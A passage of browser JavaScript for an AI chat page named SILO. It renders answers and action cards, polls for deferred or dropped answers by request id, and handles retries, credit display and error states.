    const acts = card?.querySelector(`[data-follow-acts="${CSS.escape(id)}"]`);
    const label = acts?.querySelector(`[data-follow-value="${CSS.escape(value)}"]`)?.textContent || value;
    if (acts) acts.classList.add('is-busy');
    try {
      const { data, error } = await sb.rpc('silo_action_apply_follow_up', { p_action_id: id, p_value: value });
      if (error) throw error;
      if (data && data.changed === true) {
        acts?.remove();
        const ask = card?.querySelector(`[data-follow-ask="${CSS.escape(id)}"]`);
        if (ask) ask.textContent = `${label} in SILO.`;
        setStatus(`${label} in SILO.`, 'pos', 3000);
      } else {
        // The write was refused by RLS, which changes nothing and does not
        // error. Saying "done" here would be a claim about a row that still
        // says otherwise.
        if (acts) acts.classList.remove('is-busy');
        setStatus('SILO did not change that record -- you may not have permission to edit it.', 'neg', 8000);
      }
    } catch (error) {
      if (acts) acts.classList.remove('is-busy');
      setStatus(`That could not be changed in SILO: ${String(error?.message || error)}`, 'neg', 8000);
    }
  }

  async function findExistingRecord(id) {
    const card = actionCardEl(id);
    card?.classList.add('is-busy');
    const verbs = ACTION_VERBS[card?.dataset.capability] || ACTION_VERBS.create_tracker_issue;
    try {
      const { data: s } = await sb.auth.getSession();
      const token = s?.session?.access_token;
      if (!token) throw new Error('Your session expired. Reload and ask again.');
      const res = await fetch(`${FUNCTIONS_URL}/silo-action-run`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` },
        body: JSON.stringify({ mode: 'recover', action_id: id }),
      });
      const out = await res.json().catch(() => ({}));
      if (res.ok && out?.ok) {
        settleCard(id, {
          kind: 'ok',
          title: `Found it. ${verbs.done}`,
          detail: out.message || null,
          link: out.external_url || null,
        });
        setStatus('Found it.', 'pos', 4000);
        return;
      }
      // Still unknown. A search that finds nothing is not a verdict that
      // nothing happened, so the offer to look again stays.
      settleCard(id, {
        kind: 'failed',
        title: 'Outcome unknown.',
        detail: out?.message || out?.error || `The runner answered ${res.status}.`,
        recover: true,
      });
      setStatus(out?.message || 'Still unknown.', 'warn', 8000);
    } catch (error) {
      settleCard(id, {
        kind: 'failed',
        title: 'Outcome unknown.',
        detail: `${String(error?.message || error)}. Check the connected system before asking again.`,
        recover: true,
      });
    }
  }

  function renderMessage({ role, content, queries, isError, retryable, saveCtx, images, concepts, sources, suggestWorkflow, credit, siloReports, successfulIndices, actions, requestId, reported }) {
    el('emptyState')?.remove();
    const wrap = document.createElement('div');
    wrap.className = `ac-msg ac-msg--${isError ? 'error' : role}`;
    const avatar = role === 'user' ? (session?.user?.email?.[0]?.toUpperCase() || 'U') : 'S';
    // Product Concepts: reference images attached to a user
    // message render as small thumbnails above the bubble text.
    const imagesHtml = images && images.length
      ? `<div class="ac-msg-images">${images.map(u => `<img src="${esc(u)}" alt="Reference image">`).join('')}</div>`
      : '';
    // What this answer cost in AI credit, for the person who pays only, and
    // tucked into the details rather than printed under every answer.
    const charge = creditCostsVisible ? window.SiloAICredit?.describeCharge?.(credit) : null;
    const creditHtml = charge ? `<div class="ac-credit-note">${esc(charge.text)}</div>` : '';
    let queriesHtml = '';
    if (queries && queries.length) {
      queriesHtml = `<details class="ac-queries"><summary>${queries.length} quer${queries.length === 1 ? 'y' : 'ies'} run</summary>${creditHtml}${
        queries.map(q => `<pre>${esc(q)}</pre>`).join('')
      }</details>`;
    } else if (creditHtml) {
      queriesHtml = `<details class="ac-queries"><summary>AI credit</summary>${creditHtml}</details>`;
    }
    // Pages the web search actually returned. Without these the user was told
    // a claim "came from the web" with no way to see WHICH web -- an external,
    // unverified figure standing next to queried numbers with nothing to tell
    // them apart. Rendered separately from the query panel on purpose: the two
    // have very different standing, which is the whole point.
    let sourcesHtml = '';
    if (Array.isArray(sources) && sources.length) {
      sourcesHtml = `<details class="ac-queries"><summary>${sources.length} web source${sources.length === 1 ? '' : 's'}</summary><ul style="margin:0;padding-left:18px">${
        sources.map((src) => {
          // Only http(s) becomes a link; anything else renders as inert text,
          // same guard /v3/ uses on link cells.
          const url = String(src?.url || '');
          const label = esc(src?.title || url);
          return /^https?:\/\//i.test(url) && !/\s/.test(url)
            ? `<li><a href="${esc(url)}" target="_blank" rel="noopener noreferrer">${label}</a></li>`
            : `<li>${label}</li>`;
        }).join('')
      }</ul></details>`;
    }
    // Which SILO reports the answer ran: those figures are SILO's own
    // definitions, with independent checks behind them, and the reader should
    // be able to tell them apart from a query written for this question.
    // One pill per report title (the same report run for two windows is still
    // one source to a reader); "partial" when any run of it lost a query.
    const reportNames = [];
    for (const r of Array.isArray(siloReports) ? siloReports : []) {
      if (!r || !r.title) continue;
      const label = r.status === 'partial' ? `${r.title} (partial)` : r.title;
      const seen = reportNames.findIndex((t) => t === r.title || t === `${r.title} (partial)`);
      if (seen === -1) reportNames.push(label);
      else if (r.status === 'partial') reportNames[seen] = label;
    }
    const reportsHtml = reportNames.length
      ? `<div class="ac-silo-reports">From SILO report${reportNames.length === 1 ? '' : 's'}: ${reportNames.map((t) => `<span class="bcn-pill">${esc(t)}</span>`).join(' ')}</div>`
      : '';
    // Only answers that ran real SQL are worth pinning -- a clarification
    // reply with no queries has nothing to re-run later.
    let saveHtml = '';
    const parts = window.SiloReportBuilder?.reportPartOptions(queries, successfulIndices) || [];
    if (saveCtx && parts.length) {
      const ctxId = ++saveContextSeq;
      saveContexts.set(ctxId, { question: saveCtx.question, answer: content, queries, parts, verified: Array.isArray(successfulIndices) });
      saveHtml = `<div class="ac-answer-actions"><button type="button" class="ac-save-btn" data-save-id="${ctxId}">Save report</button></div>`;
    }
    // A logged answer carries the one press. An answer already on file (the
    // person pressed, or SILO noted the dead end itself) carries nothing at
    // all: the chat never tells anyone that something was filed.
    let helpHtml = '';
    if (role === 'assistant' && !isError && requestId && !reported) {
      helpHtml = `<div class="ac-answer-actions"><button type="button" class="ac-save-btn" data-not-helpful="${esc(requestId)}">This didn't help</button></div>`;
    }
    // Errors get a short next-step note -- a retry button when the request
    // is safe to just resend (transient timeout/network issues), otherwise
    // a refresh hint (e.g. auth expired -- retrying won't fix that).
    let retryHtml = '';
    if (isError) {
      retryHtml = retryable
        ? `<div class="ac-retry-note">You can try again, or refresh the page if it keeps happening.<button type="button" class="ac-retry-btn">Try again</button></div>`
        : `<div class="ac-retry-note">If this keeps happening, refresh the page.</div>`;
    }
    // Actions this answer proposed. Nothing has happened: each card is a
    // person's decision, and the button is what performs it.
    const actionsHtml = (Array.isArray(actions) ? actions : []).map(renderActionCard).join('');
    const conceptsHtml = Array.isArray(concepts) && concepts.length
      ? (window.SiloEvidenceCard?.renderAll?.(concepts, CONCEPT_SPEC) || '')
      : '';
    // NO BUTTON UNDER AN ANSWER. Blake, 2026-12-07, looking at two Gmail
    // cards with "Start product concept workflow" sitting under them: "concept
    // card flow should go away". It offered a different kind of work than the
    // answer it was attached to, which is the same reason Product Studio and
    // New Concept came off this page's header. The workflow itself is
    // unchanged and still reachable where it belongs.
    const suggestHtml = '';
    // What this answer cost in AI credit (customer-priced, settled by the
    // server). Absent for answers from before credit existed.
    const bubble = renderBubbleContent(content, role, isError);
    wrap.innerHTML = `
      <div class="ac-avatar">${esc(avatar)}</div>
      <div>
        ${imagesHtml}
        <div class="${bubble.cls}">${bubble.html}</div>
        ${actionsHtml}
        ${conceptsHtml}
        ${suggestHtml}
        ${reportsHtml}
        ${queriesHtml}
        ${sourcesHtml}
        ${saveHtml}
        ${helpHtml}
        ${retryHtml}
      </div>`;
    el('log').appendChild(wrap);
    // ONE CARD PER ASK, AND IT IS THE NEWEST ONE. Since 20261208020000 the
    // server hands the SAME card back when a question re-proposes something
    // already waiting, so one id can appear in two messages. Every settle
    // helper on this page resolves an id with `document.querySelector`, which
    // finds the FIRST match -- so pressing the newest copy would paint the
    // older one and leave the pressed card still offering its button, which
    // is exactly the "nothing happened" confusion this change exists to end.
    // The earlier copy is removed instead: the card MOVES down the thread.
    wrap.querySelectorAll('[data-action-card]').forEach((card) => {
      const id = card.getAttribute('data-action-card');
      if (!id) return;
      el('log').querySelectorAll(`[data-action-card="${CSS.escape(id)}"]`).forEach((node) => {
        if (node !== card) node.remove();
      });
    });
    scrollToBottom();
  }

  function renderTyping() {
    const wrap = document.createElement('div');
    wrap.className = 'ac-msg ac-msg--assistant';
    wrap.id = 'typingIndicator';
    wrap.innerHTML = `
      <div class="ac-avatar">S</div>
      <div class="ac-bubble"><div class="ac-typing"><span></span><span></span><span></span></div></div>`;
    el('log').appendChild(wrap);
    scrollToBottom();
  }

  function removeTyping() {
    el('typingIndicator')?.remove();
  }

  // Looks up the answer to ONE request in silo_chat_audit_log -- used when the
  // fetch dies (a gateway timeout on a long draft, a backgrounded tab) but the
  // edge function kept running and logged a real answer.
  //
  // Keyed on the request id this tab minted, plus created_by. It used to match
  // on the QUESTION TEXT, which is not an identity: a conversation is mostly
  // short replies ("yes", "keep going", "now by month"), so a dropped request
  // could recover the answer to an EARLIER turn and present it as the reply to
  // this one -- and the select policy on that table is `created_by = auth.uid()
  // OR is_exec_or_owner()`, so for an exec the match was not scoped to their
  // own rows at all. The old recency window is gone with it: a request id is
  // unique, so age proves nothing, and the window was cutting off exactly the
  // long drafts recovery exists for.
  //
  // The FULL stored response is read first: silo_chat_responses holds the exact
  // body the page would have received (concept cards, web sources, and the
  // ai_credit the request was charged), where the audit row carries only the
  // answer text and SQL. A charged answer recovered from the audit log alone
  // showed no cost line. The audit log stays the fallback for a database
  // without that table, or a request that wrote no row there -- and then no
  // cost is shown at all, never an invented $0.
  async function tryRecoverAnswer(requestId) {
    if (!requestId || !identity.userId) return null;
    const stored = await recoverStoredResponse(requestId);
    if (stored) return stored;
    return recoverFromAuditLog(requestId);
  }

  // The asker's stored response for one request, only when it is a finished
  // ANSWER. An error body is not an answer to recover; returns null so the
  // caller falls through to the audit log exactly as before.
  async function recoverStoredResponse(requestId) {
    if (!requestId) return null;
    try {
      const { data, error } = await sb.from('silo_chat_responses')
        .select('http_status, response')
        .eq('request_id', requestId)
        .maybeSingle();
      if (error || !data?.response) return null;
      const status = Number(data.http_status) || 200;
      const body = data.response;
      if (status < 200 || status >= 300 || body.error || !body.answer) return null;
      return {
        answer: body.answer,
        queries_run: body.queries_run || [],
        concepts: body.concepts,
        sources: body.sources,
        ai_credit: body.ai_credit,
        silo_reports_used: body.silo_reports_used,
      };
    } catch {
      return null;
    }
  }

  async function recoverFromAuditLog(requestId) {
    if (!requestId || !identity.userId) return null;
    try {
      const { data } = await sb.from('silo_chat_audit_log')
        .select('answer, queries_run, status, created_at')
        .eq('request_id', requestId)
        .eq('created_by', identity.userId)
        .eq('status', 'ok')
        .order('created_at', { ascending: false })
        .limit(1)
        .maybeSingle();
      return data?.answer ? data : null;
    } catch {
      return null;
    }
  }

  function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

  // Collects a deferred answer: the server said "pending" and will write its
  // finished response to silo_chat_responses (readable only by the asker).
  // Polls until it appears, `untilMs` passes, or the person moves on. If that
  // table is not there yet (migration not applied), falls back to the audit
  // log, which carries the answer text and SQL but not concept cards or web
  // sources. Returns { http_status, response } or null.
  // WAIT_FOR_ANSWER_MS: longer than anything the server can take. Its safe
  // line is 300s (GATEWAY_SAFE_MS) plus a floored final answer and the audit
  // write; the page waiting less than that is the page throwing away an answer
  // that is about to land. Raised 2026-10-27 from 300_000 with the server's
  // own budget.
  const WAIT_FOR_ANSWER_MS = 420_000;

  async function collectDeferredResponse(requestId, askedAt, isCurrent) {
    const untilMs = askedAt + WAIT_FOR_ANSWER_MS;
    // No id, nothing that could be matched to THIS question -- never guess.
    if (!requestId) return null;
    let tableMissing = false;
    let polls = 0;
    while (isCurrent() && Date.now() < untilMs) {
      await sleep(polls < 10 ? 2000 : 4000);
      polls += 1;
      if (!isCurrent()) return null;
      // The wait is the complaint, not the length of it: before this the page
      // said one thing at ~46s and then nothing for four more minutes, which
      // reads as a hang. From there on it counts, so a long investigation
      // looks like one.
      if (polls >= 20) {
        const secs = Math.round((Date.now() - askedAt) / 1000);
        setStatus(`Still working on this one -- ${secs}s so far. Big questions can take a few minutes.`, 'info');
      }
      if (!tableMissing) {
        const { data, error } = await sb.from('silo_chat_responses')
          .select('http_status, response')
          .eq('request_id', requestId)
          .maybeSingle();
        if (error) {
          tableMissing = /42P01|PGRST205|silo_chat_responses/i.test(`${error.code || ''} ${error.message || ''}`);
        } else if (data?.response) {
          el('status').hidden = true;
          return { http_status: Number(data.http_status) || 200, response: data.response };
        }
      }
      if (tableMissing) {
        const recovered = await recoverFromAuditLog(requestId);
        if (recovered) {
          el('status').hidden = true;
          return { http_status: 200, response: { answer: recovered.answer, queries_run: recovered.queries_run || [] } };
        }
      }
    }
    return null;
  }

  function renderRecovered(recovered) {
    lastFailedRequestId = null;
    unansweredEntry = null;
    const historyEntry = { role: 'assistant', content: recovered.answer };
    if (recovered.queries_run?.length) historyEntry.queries = recovered.queries_run;
    if (Array.isArray(recovered.successful_query_indices)) historyEntry.successfulIndices = recovered.successful_query_indices;
    if (recovered.concepts?.length) historyEntry.concepts = recovered.concepts;
    if (recovered.sources?.length) historyEntry.sources = recovered.sources;
    // Only a stored response carries ai_credit; an audit-log recovery has none
    // and shows no cost line rather than a made-up one.
    if (recovered.ai_credit) historyEntry.credit = recovered.ai_credit;
    if (recovered.silo_reports_used?.length) historyEntry.siloReports = recovered.silo_reports_used;
    history.push(historyEntry);
    saveHistoryToSession();
    const question = [...history].reverse().find(m => m.role === 'user')?.content || '';
    renderMessage({ role: 'assistant', content: recovered.answer, queries: recovered.queries_run, saveCtx: { question },
      concepts: recovered.concepts, sources: recovered.sources, credit: recovered.ai_credit, siloReports: recovered.silo_reports_used, successfulIndices: recovered.successful_query_indices });
    // The request ran (and may have been charged) while this tab was not
    // listening, so the balance shown is stale whatever the source was.
    refreshCreditPill();
  }

  // Shared by both failure paths below: try to recover a completed answer
  // from the audit log before falling back to a plain error bubble. Polls a
  // few times, not just once -- a real case showed the edge function
  // finishing and logging the row only ~seconds AFTER the client's fetch
  // had already failed and a single immediate check came up empty. This
  // bridges that narrow gap without making a hard failure (bad auth, no
  // request ever sent) wait too long before showing the error.
  // `untilMs` extends the wait for a connection that DROPPED mid-answer: since
  // 2026-09-28 SILO may keep working for up to ~4.5 minutes on a broad
  // question, and the server finishes and logs the answer even if the
  // connection is lost, so giving up after twenty seconds would throw away an
  // answer that is still coming. An explicit error from the server keeps the
  // short wait. `isCurrent` stops the wait if the person starts a new chat.
  async function recoverOrShowError(requestId, fallbackContent, retryable, recoverable = true,
    { untilMs = 0, isCurrent = () => true } = {}) {
    // An answer whose audit row was rejected is not in the log, so there is
    // nothing to poll for -- show the error immediately instead of making the
    // user watch four five-second "still working" ticks for a row that will
    // never appear.
    const canPoll = recoverable && requestId;
    const POLL_ATTEMPTS = canPoll ? 4 : 0;
    const POLL_DELAY_MS = 5000;
    for (let attempt = 0; canPoll && (attempt < POLL_ATTEMPTS || Date.now() < untilMs); attempt++) {
      if (!isCurrent()) return;
      const recovered = await tryRecoverAnswer(requestId);
      if (!isCurrent()) return;
      if (recovered) {
        renderRecovered(recovered);
        setStatus('Recovered your answer after a connection drop.', 'pos', 4000);
        return;
      }
      if (attempt < POLL_ATTEMPTS - 1 || Date.now() + POLL_DELAY_MS < untilMs) {
        setStatus('Still working -- checking whether that finished...', 'info');
        await sleep(POLL_DELAY_MS);
      } else {
        break;
      }
    }
    if (!isCurrent()) return;
    el('status').hidden = true;
    renderMessage({ role: 'assistant', content: fallbackContent, isError: true, retryable });
  }

  function newRequestId() {
    try { return crypto.randomUUID(); } catch { return null; }
  }

  // Posts the current `history` as-is and renders the reply. Split out from
  // sendMessage so a failed request can be retried (via the error bubble's
  // "Try again" button) without re-pushing/re-rendering the user's message.
  //
  // Three things this owns beyond the fetch:
  //   * A FRESH access token. `session` is captured once in boot() and a tab
  //     left open past the token's lifetime was posting an expired one, which
  //     arrives as a 401 the user reads as "SILO is broken". getSession()
  //     refreshes when needed.
  //   * A REQUEST ID, minted here and sent with the body, so a dropped
  //     connection can ask the audit log for THIS request's answer.
  //   * A GENERATION check. "New chat" (and an aborted turn) invalidate the
  //     conversation a reply was meant for; a late reply to a conversation
  //     that no longer exists is dropped, not appended to whatever replaced it.
  async function askSilo() {
    const requestId = newRequestId();
    const askedAt = Date.now();
    const skipSignIn = skipSignInNext;
    skipSignInNext = false;
    const controller = new AbortController();
    const turn = { requestId, generation: conversationGeneration, controller };
    activeTurn = turn;
    const isCurrent = () => activeTurn === turn && turn.generation === conversationGeneration;

    const askedEntry = history[history.length - 1]?.role === 'user'
      ? history[history.length - 1]
      : null;

    el('btnSend').disabled = true;
    renderTyping();
    // Whether the request actually left the browser. A failure BEFORE it did
    // (an expired session, a token refresh that threw) has no audit row to
    // recover, so there is nothing to poll for and the user should see the
    // error now rather than after twenty seconds of "still working".
    let sent = false;
    try {
      const { data: fresh } = await sb.auth.getSession();
      if (!fresh?.session?.access_token) {
        removeTyping();
        unansweredEntry = askedEntry;
        renderMessage({
          role: 'assistant',
          content: 'Your sign-in has expired — nothing was sent. Refresh the page to sign in again, then ask again.',
          isError: true,
          retryable: false,
        });
        return;
      }
      session = fresh.session;
      // A long answer is saved for this page WITH THIS TOKEN when it finishes,
      // up to ~5.5 minutes from now (the server's own budget, raised
      // 2026-10-27). A token that would expire before then would have that
      // save refused, and the answer would never arrive -- so refresh one that
      // is close to expiring before sending.
      if (session.expires_at && session.expires_at * 1000 - Date.now() < 10 * 60 * 1000) {
        try {
          const { data: refreshed } = await sb.auth.refreshSession();
          if (refreshed?.session?.access_token) session = refreshed.session;
        } catch { /* keep the current token; the audit log remains the fallback */ }
      }

      sent = true;
      // From here the answer is recoverable by id even if this page goes away,
      // so write the id down where a reload can find it.
      pendingTurn = { request_id: requestId, asked_at: askedAt };
      saveHistoryToSession();
      const res = await fetch(`${FUNCTIONS_URL}/silo-chat`, {
        method: 'POST',
        signal: controller.signal,
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${session.access_token}`,
        },
        body: JSON.stringify({
          history,
          workflow: activeWorkflow,
          request_id: requestId,
          // Ask for deferred delivery: a long answer comes back as 202
          // "pending" and is collected from silo_chat_responses below, rather
          // than over a connection that something between here and the server
          // closes at ~2 minutes (measured 2026-09-28).
          async: true,
          // Which company this tab believes it is asking from. The server reads
          // the authoritative value itself and uses this only to REFUSE a
          // disagreement -- it can never widen what the asker may see.
          company_entity_id: identity.companyId,
          // So "it failed at 7:09 PM" is this person's clock, not the server's.
          conversation_id: currentConversationId(),
          time_zone: (() => { try { return Intl.DateTimeFormat().resolvedOptions().timeZone || null; } catch { return null; } })(),
          ...(skipSignIn ? { skip_sign_in: true } : {}),
        }),
      });
      let data = await res.json();
      // A long answer arrives one of two ways. Deferred (this page asks for it):
      // 202 { pending } now, the finished response collected by request id.
      // Streamed (an older server): a 200 committed early with the REAL status
      // in the body as http_status. A fast response has neither and its own
      // status is used. See supabase/functions/silo-chat/keepalive-lib.mjs.
      let status = Number(data?.http_status) || res.status;
      if (res.status === 202 && data?.pending && requestId) {
        const collected = await collectDeferredResponse(requestId, askedAt, isCurrent);
        if (!isCurrent()) return;
        if (!collected) {
          removeTyping();
          lastFailedRequestId = requestId;
          unansweredEntry = askedEntry;
          await recoverOrShowError(requestId,
            "This one is taking longer than expected and the answer hasn't arrived. It may still finish -- ask again in a minute and I'll check for it first.",
            true, true, { isCurrent });
          return;
        }
        data = collected.response;
        status = collected.http_status;
      }
      if (!isCurrent()) return;
      removeTyping();
      const ok = status >= 200 && status < 300;
      if (!ok || data.error) {
        // Two company refusals, and they want opposite things from the user.
        //
        // A switch in another tab (409): nothing was answered, and asking again
        // from this tab would hit the same wall, because this tab is the one
        // that is wrong. No retry button; drop the unanswered question rather
        // than carrying it into the next request as context for an answer that
        // never happened. Guarded because "Try again" re-enters here with the
        // same last entry.
        //
        // Verification failed (503): the server could not establish which
        // company the question belongs to and refused rather than guess.
        // Asking again is exactly the right move, so the question stays and the
        // retry button is offered. Neither polls the audit log -- there is no
        // answer to recover in either case, and polling would sit on four
        // five-second "still working" ticks for a row that will never appear.
        if ((status === 409 && data.company_changed) || (status === 503 && data.company_unverified)) {
          if (data.company_changed && history[history.length - 1]?.role === 'user') history.pop();
          saveHistoryToSession();
          lastFailedRequestId = null;
          // 409 popped the turn already; 503 kept it, so it is now an
          // unanswered turn that must not ride along on a different question.
          unansweredEntry = data.company_changed ? null : askedEntry;
          renderMessage({
            role: 'assistant',
            content: data.error,
            isError: true,
            retryable: !!data.company_unverified,
          });
          return;
        }
        // The AI service was rate limiting and the server's own retries did
        // not get through. Nothing was answered, so there is nothing in the
        // audit log to recover -- show it now with Try again, rather than
        // polling for twenty seconds first.
        // The AI account's spend cap is reached. Nothing was answered and
        // asking again cannot work until an admin raises the limit, so show
        // it now and offer no Try again.
        // Out of AI credit: nothing ran and nothing was charged. Asking again
        // cannot work until credit is added, so no Try again.
        if (status === 402 && data.credit_exhausted) {
          unansweredEntry = askedEntry;
          renderMessage({ role: 'assistant', content: data.error, isError: true, retryable: false });
          refreshCreditPill();
          return;
        }
        if (status === 503 && data.provider_spend_limit) {
          unansweredEntry = askedEntry;
          renderMessage({ role: 'assistant', content: data.error, isError: true, retryable: false });
          return;
        }
        if (status === 503 && data.provider_busy) {
          lastFailedRequestId = requestId;
          unansweredEntry = askedEntry;
          renderMessage({ role: 'assistant', content: data.error, isError: true, retryable: true });
          return;
        }
        // A slow request can come back as a non-2xx gateway/platform
        // response (e.g. a timeout) rather than throwing -- that resolves
        // here, not in the catch below, but the edge function may well have
        // kept running and already logged a real answer (confirmed live:
        // both res-not-ok cases here had a matching status='ok' row in
        // silo_chat_audit_log). Try recovery here too, not just on a thrown
        // network exception.
        lastFailedRequestId = requestId;
        unansweredEntry = askedEntry;
        // A body with no `error` of our own is the PLATFORM talking (a
        // gateway or worker error page), so the function may still be
        // working -- wait out its window. An error SILO wrote itself is final.
        await recoverOrShowError(requestId, data.error || 'Something went wrong.', data.retryable, true,
          data.error ? { isCurrent } : { untilMs: askedAt + WAIT_FOR_ANSWER_MS, isCurrent });
        return;
      }
      const historyEntry = { role: 'assistant', content: data.answer };
      if (data.queries_run && data.queries_run.length) historyEntry.queries = data.queries_run;
      if (Array.isArray(data.successful_query_indices)) historyEntry.successfulIndices = data.successful_query_indices;
      // Product Concepts: persist the concept rows alongside the answer for
      // the same reason `queries` is persisted -- without this the card is
      // rendered once and then lost on the next page load, since restore
      // replays only what the history entry carries. Reported live: a
      // refresh mid-draft made the drafted concept vanish from the thread
      // even though the row existed in the database the whole time.
      if (data.concepts && data.concepts.length) historyEntry.concepts = data.concepts;
      // Same reasoning for the web sources behind a web_search-backed answer:
      // replay can only show what the entry carries.
      if (data.sources && data.sources.length) historyEntry.sources = data.sources;
      // A card is the only way to send, so a reload must not eat it. The
      // proposal lives in the database; what is stored here is the card, and
      // restore asks the database which of them are still open before drawing
      // any of them.
      if (data.proposed_actions && data.proposed_actions.length) historyEntry.actions = data.proposed_actions;
      if (data.ai_credit) historyEntry.credit = data.ai_credit;
      if (data.silo_reports_used && data.silo_reports_used.length) historyEntry.siloReports = data.silo_reports_used;
      // Only an answer the server LOGGED can be reported: the id is the
      // pointer the report is filed against. An unlogged one gets no button.
      const loggedId = typeof data.request_id === 'string' && data.audit_logged !== false ? data.request_id : null;
      if (loggedId) historyEntry.requestId = loggedId;
      if (data.reported === true) historyEntry.reported = true;
      if (data.sign_in && data.sign_in.connection_id) historyEntry.signIn = data.sign_in;
      if (Array.isArray(data.next_steps) && data.next_steps.length) historyEntry.nextSteps = data.next_steps.slice(0, 2);
      if (data.choice && Array.isArray(data.choice.options) && data.choice.options.length) historyEntry.choice = data.choice;
      history.push(historyEntry);
      unansweredEntry = null;
      saveHistoryToSession();
      const question = [...history].reverse().find(m => m.role === 'user')?.content || '';
      renderMessage({ role: 'assistant', content: data.answer, queries: data.queries_run, saveCtx: { question }, concepts: data.concepts, sources: data.sources, suggestWorkflow: data.suggest_workflow, credit: data.ai_credit, siloReports: data.silo_reports_used, successfulIndices: data.successful_query_indices, actions: data.proposed_actions, requestId: loggedId, reported: data.reported === true });
      if (historyEntry.signIn) renderSignInCard(historyEntry.signIn, question);
      renderNextSteps(historyEntry.nextSteps, historyEntry.choice);
      if (data.retry_action && data.retry_action.action_id) renderRetryCard(data.retry_action);
      // A VERDICT THE SERVER SETTLED ITSELF. Typing "approved" used to reach
      // the model like any other question; now SILO runs the one waiting card
      // and hands back the runner's own answer, so the card above is painted
      // exactly as a press would paint it -- otherwise it would go on offering
      // a button for work that is already done.
      if (data.settled_action?.action_id) {
        const settled = data.settled_action;
        if (settled.cancelled) {
          settleCard(settled.action_id, { kind: 'failed', title: 'Left alone.', detail: 'Nothing was sent or filed.' });
          loadWaitingWork();
        } else {
          paintActionOutcome(settled.action_id, {
            ok: settled.ok === true,
            status: settled.http_status || 200,
            out: settled.run || {},
          });
        }
      }
      // The free action route answers with a question when the action is
      // missing something SILO keeps on a record. The ask card carries the
      // answer back, and the send is built from it.
      if (data.needs_input && Array.isArray(data.needs_input.inputs) && data.needs_input.inputs.length) {
        renderNeedsInput(data.needs_input);
      }
      if (data.choose_connection && Array.isArray(data.choose_connection.choices) && data.choose_connection.choices.length > 1) {
        renderChooseConnection(data.choose_connection);
      }
      if (data.ai_credit && data.ai_credit.status !== 'not_metered') refreshCreditPill();
      // The edge function only sends this when the audit INSERT was rejected.
      // It means this answer is not in the log, so a later "Try again" cannot
      // find it -- worth knowing before promising a recovery that cannot work.
      if (data.audit_logged === false) lastFailedRequestId = null;
    } catch (err) {
      if (!isCurrent()) return;
      removeTyping();
      // An aborted request is a deliberate cancellation ("New chat" mid-answer),
      // not a failure -- say nothing rather than showing an error for something
      // the user just asked for.
      if (err?.name === 'AbortError') return;
      // "Load failed" (or any network-level drop) usually means the
      // connection died while waiting, NOT that the request failed --
      // Product Concepts drafts run several tool-rounds server-side and
      // can take long enough for a flaky mobile connection or an
      // app-backgrounding to kill the fetch after the edge function
      // already finished and logged a real answer. Recover it from
      // silo_chat_audit_log (the caller can already read their own rows)
      // instead of discarding a completed answer and forcing an expensive
      // full re-ask.
      lastFailedRequestId = sent ? requestId : null;
      unansweredEntry = askedEntry;
      // Wait out the server's whole working window, not twenty seconds: the
      // answer may still be on its way. One window, shared with the deferred
      // path -- this was a separate 290_000 and stayed behind when the
      // server's budget moved on 2026-10-27, which is exactly how a page ends
      // up giving up 12 seconds before the answer lands.
      await recoverOrShowError(sent ? requestId : null, 'Request failed: ' + err.message, true, sent,
        { untilMs: askedAt + WAIT_FOR_ANSWER_MS, isCurrent });
    } finally {
      // Whatever happened, this turn is no longer in flight: either it was
      // rendered, or it left an error bubble with its own "Try again", which
      // checks the same id. Leaving it set would have the next page load
      // re-poll for an answer the user has already been shown.
      if (pendingTurn?.request_id === requestId) {
        pendingTurn = null;
        saveHistoryToSession();
      }
      if (activeTurn === turn) activeTurn = null;
      if (turn.generation === conversationGeneration) {
        el('btnSend').disabled = false;
        el('input').focus();
      }
    }
  }

  /** Picks up a question that was still running when the page went away.
   *
   *  Reuses recoverOrShowError rather than a second collection loop: it polls
   *  the stored response and then the audit log by id, renders the answer the
   *  same way a recovered one is rendered, and falls back to the same error
   *  bubble -- whose "Try again" checks this very id before paying for a
   *  re-ask. The window is measured from when the question was ASKED, so a
   *  reload five minutes later does the short catch-up poll and stops, while a
   *  reload ten seconds in waits out the rest of the server's budget. */
  async function resumePendingAnswer(pending) {
    const turn = { requestId: pending.request_id, generation: conversationGeneration, controller: new AbortController() };
    activeTurn = turn;
    const isCurrent = () => activeTurn === turn && turn.generation === conversationGeneration;
    pendingTurn = pending;
    lastFailedRequestId = pending.request_id;
    unansweredEntry = history[history.length - 1] || null;
    el('btnSend').disabled = true;
    renderTyping();
    try {
      await recoverOrShowError(pending.request_id,
        "This one was still running when the page reloaded, and the answer hasn't arrived. It may still finish -- ask again in a minute and I'll check for it first.",
        true, true, { untilMs: pending.asked_at + WAIT_FOR_ANSWER_MS, isCurrent });
    } finally {
      // No `return` in here: it would swallow anything recoverOrShowError
      // threw AND leave the composer disabled. The id is dropped either way --
      // this turn is resolved, answered or not -- but only a turn that is
      // still the current one may touch the screen or rewrite the stored
      // conversation, which "New chat" has already replaced.
      const stillMine = pendingTurn?.request_id === pending.request_id;
      pendingTurn = stillMine ? null : pendingTurn;
      if (isCurrent()) {
        removeTyping();
        if (stillMine) saveHistoryToSession();
        activeTurn = null;
        el('btnSend').disabled = false;
      }
    }
  }

  // "Try again" on a retryable error bubble: a slow Product Concepts draft
  // can genuinely still be running server-side by the time a human notices
  // the error and clicks this (real case: 14 tool rounds, well over a
  // minute) -- check whether THAT request finished before paying for a full
  // re-ask that repeats the whole expensive generation.
  async function retryAsk() {
    if (activeTurn) { setStatus('Still working on your last question…', 'info', 3000); return; }
    const pending = lastFailedRequestId;
    if (pending) {
      setStatus('Checking whether that already finished...', 'info');
      const recovered = await tryRecoverAnswer(pending);
      if (recovered) {
        renderRecovered(recovered);
        setStatus('Recovered your answer -- no need to re-run it.', 'pos', 4000);
        lastFailedRequestId = null;
        el('btnSend').disabled = false;
        return;
      }
    }
    lastFailedRequestId = null;
    el('status').hidden = true;
    await askSilo();
  }

  async function sendMessage(text) {
    const images = pendingImages.map(p => p.url);
    if (!text.trim() && !images.length) return;
    // Enter submits, and Enter does not care that the Send button is disabled
    // -- so a second question could be posted while the first was still
    // running, with a half-built history and two replies racing to append to
    // it. One turn at a time; the text is left in the box rather than eaten.
    if (activeTurn) { setStatus('Still working on your last question — one at a time.', 'info', 3000); return; }
    // Whatever was offered under the last answer was offered before this
    // message; it goes the moment the person says something else.
    root.querySelectorAll('#log [data-next-steps]').forEach((node) => node.remove());

